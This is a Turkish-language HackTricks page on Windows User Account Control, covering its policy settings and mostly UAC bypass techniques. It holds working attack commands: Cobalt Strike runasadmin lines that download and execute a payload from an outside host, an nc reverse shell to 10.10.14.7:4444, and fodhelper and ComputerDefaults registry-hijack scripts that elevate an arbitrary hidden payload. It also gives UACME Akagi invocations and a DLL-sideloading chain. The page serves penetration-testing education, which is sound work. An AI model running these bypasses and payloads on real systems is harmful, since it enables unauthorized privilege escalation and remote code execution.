# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Kullanıcı Hesabı Denetimi

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Kullanıcı Hesabı Denetimi (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works), **yükseltilmiş yetkiler gerektiren işlemler için onay istemi** gösteren bir özelliktir. Uygulamaların farklı `integrity` düzeyleri vardır ve **yüksek düzeyde** çalışan bir program, **sistemin güvenliğini tehlikeye atma potansiyeli taşıyan** görevleri gerçekleştirebilir. UAC etkin olduğunda, yönetici bir uygulama veya görevin çalışması için sisteme yönetici düzeyinde erişim vermediği sürece, uygulamalar ve görevler her zaman **yönetici olmayan bir hesabın güvenlik bağlamında çalışır** . Yöneticileri istenmeyen değişikliklerden koruyan bir kolaylık özelliğidir ancak bir güvenlik sınırı olarak kabul edilmez.<sup>[[2]](#references)</sup>

Bütünlük düzeyleri hakkında daha fazla bilgi:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

UAC etkinken yönetici kullanıcıya 2 belirteç verilir: normal işlemleri orta bütünlük düzeyinde gerçekleştirmek için standart kullanıcı belirteci ve yönetici ayrıcalıklarını içeren bir belirteç.

Bu [sayfa](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works), UAC'nin nasıl çalıştığını ayrıntılı olarak ele alır; oturum açma sürecini, kullanıcı deneyimini, UAC mimarisini de kapsar.<sup>[[2]](#references)</sup> Yöneticiler, UAC'nin kendi kuruluşlarına özgü işleyişini yerel düzeyde güvenlik ilkelerini kullanarak (secpol.msc aracılığıyla) yapılandırabilir, ya da bir Active Directory etki alanı ortamında Grup İlkesi Nesneleri (GPO) aracılığıyla yapılandırıp dağıtabilir. Çeşitli ayarlar [burada](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings) ayrıntılı olarak ele alınmaktadır. UAC için ayarlanabilen 10 Grup İlkesi ayarı vardır. Aşağıdaki tabloda daha fazla bilgi verilmiştir:

| Grup İlkesi Ayarı                                                                                                                                                                                                                                                                                                                                                           | Kayıt Defteri Anahtarı                | Varsayılan Ayar                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Kullanıcı Hesabı Denetimi: Yerleşik Yönetici hesabı için Yönetici Onay Modu](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Devre dışı)                                             |
| [Kullanıcı Hesabı Denetimi: Yönetici Onay Modu'ndaki yöneticiler için yükseltme isteminin davranışı](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Güvenli masaüstünde Windows dışı ikili dosyalar için onay iste) |
| [Kullanıcı Hesabı Denetimi: Standart kullanıcılar için yükseltme isteminin davranışı](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Güvenli masaüstünde kimlik bilgilerini iste)         |
| [Kullanıcı Hesabı Denetimi: Uygulama yüklemelerini algıla ve yükseltme iste](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Etkin; Enterprise sürümünde varsayılan olarak devre dışı)           |
| [Kullanıcı Hesabı Denetimi: Yalnızca imzalanmış ve doğrulanmış yürütülebilir dosyaların ayrıcalıklarını yükselt](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Devre dışı)                                             |
| [Kullanıcı Hesabı Denetimi: Yalnızca güvenli konumlara yüklenmiş UIAccess uygulamalarının ayrıcalıklarını yükselt](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Etkin)                                              |
| [Kullanıcı Hesabı Denetimi: Tüm yöneticileri Yönetici Onay Modu'nda çalıştır](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Etkin)                                              |
| [Kullanıcı Hesabı Denetimi: UIAccess uygulamalarının güvenli masaüstünü kullanmadan yükseltme istemesine izin ver](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Devre dışı)                                             |
| [Kullanıcı Hesabı Denetimi: Yükseltme istenirken güvenli masaüstüne geç](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Etkin)                                              |
| [Kullanıcı Hesabı Denetimi: Dosya ve kayıt defterine yazma başarısızlıklarını kullanıcıya özel konumlara sanallaştır](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Etkin)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Windows'ta yazılım yüklemeye yönelik ilkeler

**Yerel güvenlik ilkeleri** (çoğu sistemde "secpol.msc"), varsayılan olarak **yönetici olmayan kullanıcıların yazılım yüklemesini engelleyecek** şekilde yapılandırılmıştır. Bu, yönetici olmayan bir kullanıcı yazılımınızın yükleyicisini indirebilse bile yönetici hesabı olmadan çalıştıramayacağı anlamına gelir.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>UAC'nin Yükseltme İstemesini Zorlayan Kayıt Defteri Anahtarları

Yönetici hakları olmayan standart bir kullanıcı olarak, belirli işlemleri gerçekleştirmeye çalıştığında "standart" hesabın **UAC tarafından kimlik bilgileri için uyarılmasını** sağlayabilirsiniz. Bu işlem, yönetici izinleri gerektiren belirli **kayıt defteri anahtarlarının** değiştirilmesini gerektirir; ancak **UAC atlatması** varsa veya saldırgan zaten yönetici olarak oturum açmışsa bu geçerli değildir.

Kullanıcı **Yöneticiler** grubunda olsa bile bu değişiklikler, yönetim işlemlerini gerçekleştirmek için kullanıcının **hesap kimlik bilgilerini yeniden girmesini** zorunlu kılar.

**Uygulamada bu yalnızca yükseltilmiş bir belirteciniz, UAC atlatmanız veya bu anahtarları değiştirmenize olanak tanıyan bir yanlış yapılandırmanız varsa işe yarar; aksi takdirde kayıt defterine yazma işlemi engellenir.**

Değiştirmeniz gereken kayıt defteri anahtarları ve girdileri (varsayılan değerleri parantez içinde) şunlardır:

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Bu işlem Yerel Güvenlik İlkesi aracı üzerinden elle de yapılabilir. Değişiklik yapıldıktan sonra yönetim işlemlerinde kullanıcının kimlik bilgilerini yeniden girmesi istenir.

### <span class="translation-source-anchor" id="note"></span>Not

**Kullanıcı Hesabı Denetimi bir güvenlik sınırı değildir.** Bu nedenle standart kullanıcılar, yerel ayrıcalık yükseltme açığından yararlanmadan hesaplarından çıkıp yönetici hakları elde edemez.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Bir kullanıcıdan 'bilgisayara tam erişim' isteme

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>UAC Ayrıcalıkları

- Internet Explorer Korumalı Modu, yüksek bütünlük düzeyindeki işlemlerin (web tarayıcıları gibi) düşük bütünlük düzeyindeki verilere (geçici Internet dosyaları klasörü gibi) erişmesini önlemek için bütünlük denetimleri kullanır. Bu, tarayıcı düşük bütünlük belirtecine sahip olarak çalıştırılarak yapılır. Tarayıcı düşük bütünlük bölgesinde depolanan verilere erişmeye çalıştığında işletim sistemi işlemin bütünlük düzeyini denetler ve erişime buna göre izin verir. Bu özellik, uzaktan kod yürütme saldırılarının sistemdeki hassas verilere erişmesini önlemeye yardımcı olur.
- Bir kullanıcı Windows'ta oturum açtığında sistem, kullanıcının ayrıcalıklarının listesini içeren bir erişim belirteci oluşturur. Ayrıcalıklar, kullanıcının hakları ve yeteneklerinin birleşimi olarak tanımlanır. Belirteç ayrıca, kullanıcının bilgisayarda ve ağdaki kaynaklarda kimliğini doğrulamak için kullanılan kimlik bilgilerini de içerir.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Otomatik yönetici oturum açma

Windows'u başlangıçta belirli bir kullanıcıyla otomatik olarak oturum açacak şekilde yapılandırmak için **`AutoAdminLogon` kayıt defteri anahtarını** ayarlayın. Bu, kiosk ortamlarında veya test amaçları için kullanışlıdır. Parolayı kayıt defterinde açığa çıkardığından bunu yalnızca güvenli sistemlerde kullanın.

Aşağıdaki anahtarları Kayıt Defteri Düzenleyicisi'ni veya `reg add` komutunu kullanarak ayarlayın:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = kullanıcı adı
  - `DefaultPassword` = parola

Normal oturum açma davranışına dönmek için `AutoAdminLogon` değerini 0 olarak ayarlayın.

## <span class="translation-source-anchor" id="uac-bypass"></span>UAC atlatma

> [!TIP]
> Kurbanın sistemine grafik arayüz üzerinden erişiminiz varsa, UAC istemi göründüğünde "Evet" düğmesine tıklamanız yeterli olduğundan UAC'yi atlatmak kolaydır.

UAC atlatma işlemi şu durumda gereklidir: **UAC etkinse, işleminiz orta bütünlük bağlamında çalışıyorsa ve kullanıcınız yöneticiler grubuna üyeyse**.

UAC en yüksek güvenlik düzeyindeyken (Her zaman), diğer düzeylerden herhangi birindeyken (Varsayılan) olduğundan **atlatılmasının çok daha zor olduğunu** belirtmek önemlidir.

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Orta bütünlük düzeyindeki bir kabuktan hızlı ön değerlendirme

Bir atlatma yöntemi denemeden önce doğru senaryoda olduğunuzu doğrulayın ve ana makinenin derlemesini bilinen, çalışan yöntemlerle eşleştirin:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Uygulamaya yönelik notlar:
- `EnableLUA=0` ise atlatma yöntemine gerek yoktur: Herhangi bir yönetici belirteci doğrudan yüksek bütünlük düzeyi isteyebilir.
- `ConsentPromptBehaviorAdmin=2` veya `5`, otomatik yükseltme/COM tabanlı atlatmalar için yaygın senaryodur.
- `Always Notify` çıtayı yükseltir; ancak başarısız olacağını varsaymak yerine tam derlemeyi yine de test etmelisiniz: UACME, modern Windows derlemelerinde `AlwaysNotify compatible` bazı yöntemleri hâlâ izlemektedir.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC devre dışı

UAC zaten devre dışıysa (`ConsentPromptBehaviorAdmin` değeri **`0`** ise), aşağıdaki gibi bir yöntemle **yönetici ayrıcalıklarıyla ters kabuk çalıştırabilirsiniz** (yüksek bütünlük düzeyi):

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Belirteç çoğaltma yoluyla UAC atlatma

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>Yerel RPC + yeniden kullanılabilir hata ayıklama nesnesi

AppInfo yerel RPC arabirimi `201ef99a-7fa0-444c-9399-19ba84f12a1a`, hata ayıklama etkin bir işlem oluşturabilir. Aynı iş parçacığında hata ayıklama yoluyla oluşturulan işlemler, iş parçacığının hata ayıklama nesnesini paylaşır; oluşturma hata ayıklama olayı, RPC sonucu yalnızca sınırlı erişim sağlasa bile tam erişimli bir işlem tanıtıcısı taşır. Bu sayede hata ayıklama nesnesinin yeniden kullanımı, Yöneticiler grubunun orta bütünlük düzeyindeki bir üyesi için UAC ilkel öğesine dönüşür.<sup>[[11]](#references)[[12]](#references)</sup>

Uygulanabilir bir işlem zinciri şöyledir:<sup>[[11]](#references)[[12]](#references)</sup>

1. Hata ayıklama etkin, yükseltilmemiş geçici bir işlem oluşturmak için yerel RPC yöntemini doğrudan veya `NdrAsyncClientCall` üzerinden çağırın.
2. `ProcessDebugObjectHandle` değerini `NtQueryInformationProcess` ile sorgulayın, `NtRemoveProcessDebug` ile ayırın, nesneyi saklayın ve geçici işlemi sonlandırın.
3. Güvenilir, otomatik olarak yükseltilmiş bir işlem oluşturmak için aynı RPC arabirimini kullanın; ardından `DbgUiSetThreadDebugObject` aracılığıyla kayıtlı nesneyi çağıran iş parçacığıyla ilişkilendirin.
4. `WaitForDebugEvent` çağrısıyla `CREATE_PROCESS_DEBUG_EVENT` işlem tanıtıcısını alın; devam etmeden önce `NtDuplicateObject` ile çoğaltın.
5. Çoğaltılmış tanıtıcıyı `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` öğesine verin ve genişletilmiş bir başlangıç bilgisi yapısıyla yükü başlatın. Bu, hem yükseltilmiş işlem bağlamını yeniden kullanır hem de alt işlemin güvenilir görünen bir üst işlem ilişkisine sahip olmasını sağlar.

Yalnızca otomatik olarak yükseltilen ikili dosyaya değil, kısa olay dizisine odaklanın: yerel AppInfo RPC işlem oluşturma, `ProcessDebugObjectHandle` sorguları, hata ayıklayıcıyı ayırma/yeniden bağlama, hemen ardından gelen oluşturma hata ayıklama olayı, tanıtıcı çoğaltma, ve kayıtlı üst işlemi, oluşturma API'lerini kullanan işlemle eşleşmeyen bir alt işlem.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**Son derece** temel UAC "atlatma" yöntemi (dosya sistemine tam erişim)

Yöneticiler grubunda bulunan bir kullanıcının kabuğuna sahipseniz, SMB (dosya sistemi) üzerinden paylaşılan **C$ sürücüsünü** yerel olarak yeni bir diske bağlayabilir ve **dosya sistemindeki her şeye erişebilirsiniz** (Yönetici ana klasörü dahil).

> [!WARNING]
> **Bu numara artık işe yaramıyor gibi görünüyor**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Cobalt Strike ile UAC atlatma

Cobalt Strike teknikleri yalnızca UAC en yüksek güvenlik düzeyine ayarlanmamışsa işe yarar

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** ve **Metasploit** de **UAC**'yi **atlatmak** için çeşitli modüller sunar.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Yükseltilmiş COM arabirimleri (`ICMLuaUtil` / `CMSTPLUA`)

Otomatik olarak yükseltilen COM nesneleri, güncel derlemelerde de UAC açısından kullanılabilir bir saldırı yüzeyi olmaya devam ediyor. `ICMLuaUtil`, UACME tarafından güncel Windows sürümlerinde çalışır durumda olarak izlenmeye devam ediyor ve saldırı araçları, etkileşimli bir masaüstü işlemini birleştirerek `CMSTPLUA`'yı uyarlamayı sürdürüyor, 64 bit yürütme ve bazen PEB/işlem taklidi, COM Yükseltme Moniker'ini çağırmadan önce.<sup>[[3]](#references)</sup>

Pratik ipuçları:
- Kullanıcının **etkileşimli oturumunda** **64 bitlik** bir işlemi tercih edin (genellikle `explorer.exe` veya onun alt işlemlerinden biri).
- Ham bir kabuk başarısız olursa, saf bir `CreateProcess` sarmalayıcısı yerine BOF / UACME uygulamasından yeniden deneyin.
- Alt işlemin **ayrı, yükseltilmiş bir işlemde** çalışmasını bekleyin; birçok BOF, mevcut beacon'ı yerinde yükseltmez.

### KRBUACBypass

[https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass) içindeki belgeler ve araç

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>UAC atlatma açıkları

[**UACME**](https://github.com/hfiref0x/UACME), UAC atlatma tekniklerinden oluşan bir koleksiyondur. Visual Studio veya MSBuild ile derleyin; derleme birkaç yürütülebilir dosya oluşturur (örneğin, `Source\Akagi\output\x64\Debug\Akagi.exe`), bu nedenle hedef derlemeye uygun yöntemi seçin.<sup>[[3]](#references)</sup>\
Dikkatli olun: bazı atlatma yöntemleri kullanıcıyı uyarabilecek görünür programlar veya istemler başlatır.<sup>[[3]](#references)</sup>

UACME, her tekniğin çalışmaya başladığı **derleme sürümünü** belirtir.<sup>[[3]](#references)</sup> Sürümlerinizde etkili olan bir tekniği arayabilirsiniz:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Ayrıca, [bu](https://en.wikipedia.org/wiki/Windows_10_version_history) sayfayı kullanarak derleme sürümlerinden Windows sürümü `1607`'yi öğrenebilirsiniz.

Uygulanabilir bir iş akışında önce **ana bilgisayarın derleme sürümünü belirleyin**, ardından eşleşen yöntemi çalıştırın:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage`, yerel derleme sürümünü bilinen UAC yöntemleriyle hızla karşılaştırır; bu da işe yaramayan PoC'leri çabucak elemek için kullanışlıdır.<sup>[[4]](#references)</sup>
- Bir atlatma yöntemini belirli bir derleme sürümüyle eşleştirmek için en iyi herkese açık katalog hâlâ `UACME`'dir. 3.7.1 sürümü 83–85 numaralı yöntemleri ekledi; önceki sürüm ise mevcut yöntemleri **Windows 11 25H2**'ye karşı yeniden test etti. Eski bir PoC'nin değişiklik yapılmadan hâlâ geçerli olduğunu varsaymak yerine yöntem tablosunu ve sürüm notlarını yeniden kontrol edin.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Always Notify ile uyumlu WNF/UIAccess zincirleri (UACME 3.7.1)

`Always Notify`, tüm UAC atlatma yöntemlerini ortadan kaldırmaz. UACME 3.7.1, kullanıcı denetimindeki ortam/protokol durumunu yükseltilmiş zamanlanmış görev veya UIAccess davranışıyla birleştiren üç yeni x64 yöntemi uygular ve bunların tümünü `AlwaysNotify compatible` olarak işaretler:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** WNF tarafından tetiklenen `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` yükseltilmiş `taskhostw.exe`'nin `unifiedconsent.dll`'yi yan yüklemesini sağlamak için `SystemRoot`'u yeniden yönlendirin. UACME, bu yöntemin Windows 10 derleme 19041'den itibaren geçerli olduğunu belirtir.
- **84 — TabTip:** Aynı ortam değişkeni yöntemini UIAccess `TabTip.exe`'ye uygulayın. Bu dosya, derleme sürümüne bağlı olarak `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` veya `rsaenh.dll` yükler; ardından ortaya çıkan yüksek bütünlüklü UIAccess bağlamından devam edin. UACME, bu yöntemin Windows 8.1 / Server 2016'dan itibaren geçerli olduğunu belirtir.
- **85 — Narrator:** kullanıcıya özgü `feedback-hub` protokolünü ele geçirin, `Alt+CapsLock+F` ile Narrator'ı yönetin ve ardından `OskSupport.dll`'yi yan yükleyen, yazılabilir bir `osk.exe` kopyası başlatın. Bu yöntem etkileşimli bir masaüstü gerektirir ve Windows 10 1809 / Server 2019'dan itibaren geçerlidir.

UACME belgelerinde anlatıldığı şekilde yük birimlerini ve Akagi'yi derledikten sonra, eşleşen yöntem numarasını çağırın (isteğe bağlı komut varsayılan olarak `cmd.exe`'dir):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

84 ve 85 numaralı yöntemler UIAccess/masaüstü etkileşimine bağlıdır; bu nedenle bunların Oturum 0'dan veya etkileşimli olmayan bir hizmet kabuğundan değişiklik yapılmadan çalışmasını beklemeyin. Üçü de ortam/protokol durumunu değiştirir ve DLL'leri hazırlar; uygulamayı inceleyin ve testten sonra bu kalıntıları kaldırın.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Quick Assist WebView2 yükleyici geçersiz kılması (Her Zaman Bildir)

Klasik UAC'de, imzalı UIAccess `QuickAssist.exe`, **Her Zaman Bildir** ayarında bile izin istemi olmadan başlatılabilir. WebView2 yükleyicisi, seçilen klasörü gösteren `QuickAssist.exe` dize değerine sahip, kullanıcı başına tanımlanan `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` geçersiz kılmasını kabul eder. Bu klasörde `EBWebView\x64\EmbeddedBrowserWebView.dll` konumunda bir saldırgan DLL'si (32 bit derleme için `x86`) varsa, DLL Yüksek bütünlük düzeyindeki UIAccess işlemi içinde yüklenir. Bu, **henüz bir yönetici belirteci değildir**: yönetici ayrıcalıkları elde etmek için aynı masaüstünde penceresi bulunan mevcut bir Yüksek bütünlük düzeyindeki işleme geçin veya böyle bir işlem oluşturan erişilebilir bir yükseltilmiş görevi başlatın; [UIAccess pencere kancası/işlem tanıtıcısı iş akışını](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape) kullanın.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Orijinal PoC, WebView2 DLL'sini ve sürüm kaynağını paketler, geçici geçersiz kılmayı yazar, `ms-quick-assist:` öğesini başlatır ve ardından oluşturduğu dosyaları kaldırır. PoC'yi ve örnek DLL'sini derleyin, ardından Quick Assist ve WebView2'nin yüklü olduğu etkileşimli bir istemci oturumunda test edin; UACME'deki **81** numaralı yöntem de başka bir uygulamadır. Bunun güncel **Yönetici Koruması** derlemelerinde çalıştığını varsaymayın: Microsoft, UIAccess başlatmalarını filtrelenmiş bir gölge yönetici belirteci kullanacak şekilde değiştirdi; bu da söz konusu yükleyici geçersiz kılması için ortak kullanıcı profili önkoşulunu ortadan kaldırdı.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>UAC Atlatma – fodhelper.exe (Kayıt Defteri ele geçirme)

Güvenilir `fodhelper.exe` ikili dosyası, modern Windows sürümlerinde otomatik olarak yükseltilir. Başlatıldığında, `DelegateExecute` fiilini doğrulamadan aşağıdaki kullanıcıya özgü kayıt defteri yolunu sorgular. Buraya bir komut yerleştirmek, Orta Bütünlük düzeyindeki bir işlemin (kullanıcı Administrators grubundaysa) UAC istemi olmadan Yüksek Bütünlük düzeyinde bir işlem başlatmasını sağlar.

fodhelper tarafından sorgulanan kayıt defteri yolu:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>PowerShell adımları (yükünüzü ayarlayın, ardından tetikleyin)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Geçerli kullanıcı Administrators grubunun üyesiyse ve UAC düzeyi varsayılan/gevşek ayardaysa çalışır (ek kısıtlamalarla Her Zaman Bildir ayarı değil).
- 64 bit Windows'ta 32 bitlik bir işlemden 64 bit PowerShell başlatmak için `sysnative` yolunu kullanın.
- Yük herhangi bir komut olabilir (PowerShell, cmd veya EXE yolu). Gizlilik için kullanıcıdan girdi isteyen arayüzlerden kaçının.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Aynı `ms-settings` işleyicisi için `ComputerDefaults.exe` tetikleyicisi

`ComputerDefaults.exe`, `fodhelper.exe` ile aynı kullanıcıya özgü `ms-settings\Shell\Open\command` ilişkilendirmesini çözümler.<sup>[[13]](#references)[[14]](#references)</sup> Yukarıda varsayılan komutu ve boş `DelegateExecute` değerini ayarladıktan sonra alternatif tetikleyici olarak `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` kullanın; kayıt defteri kurulumunu yinelemeyin.<sup>[[13]](#references)[[14]](#references)</sup> `fodhelper.exe` ile ilgili yukarıdaki notlarda belirtilen Orta Bütünlük düzeyindeki yönetici ve UAC ilkesi ön koşulları burada da geçerlidir.<sup>[[2]](#references)[[3]](#references)</sup> UACME bu tetikleyiciyi Windows 10 RS4'ten (derleme 17134) itibaren katalogluyor; bu nedenle hedef derlemede doğrulayın.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>CurVer/uzantı ele geçirme varyantı (yalnızca HKCU)

`fodhelper.exe`'yi kötüye kullanan yakın tarihli örnekler, `DelegateExecute`'ten kaçınıyor ve bunun yerine kullanıcıya özgü `CurVer` değeri üzerinden `ms-settings` ProgID'sini **yönlendiriyor** . Otomatik yükseltilen ikili dosya işleyiciyi yine `HKCU` altında çözümler; dolayısıyla anahtarları yerleştirmek için yönetici belirtecine gerek yoktur:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

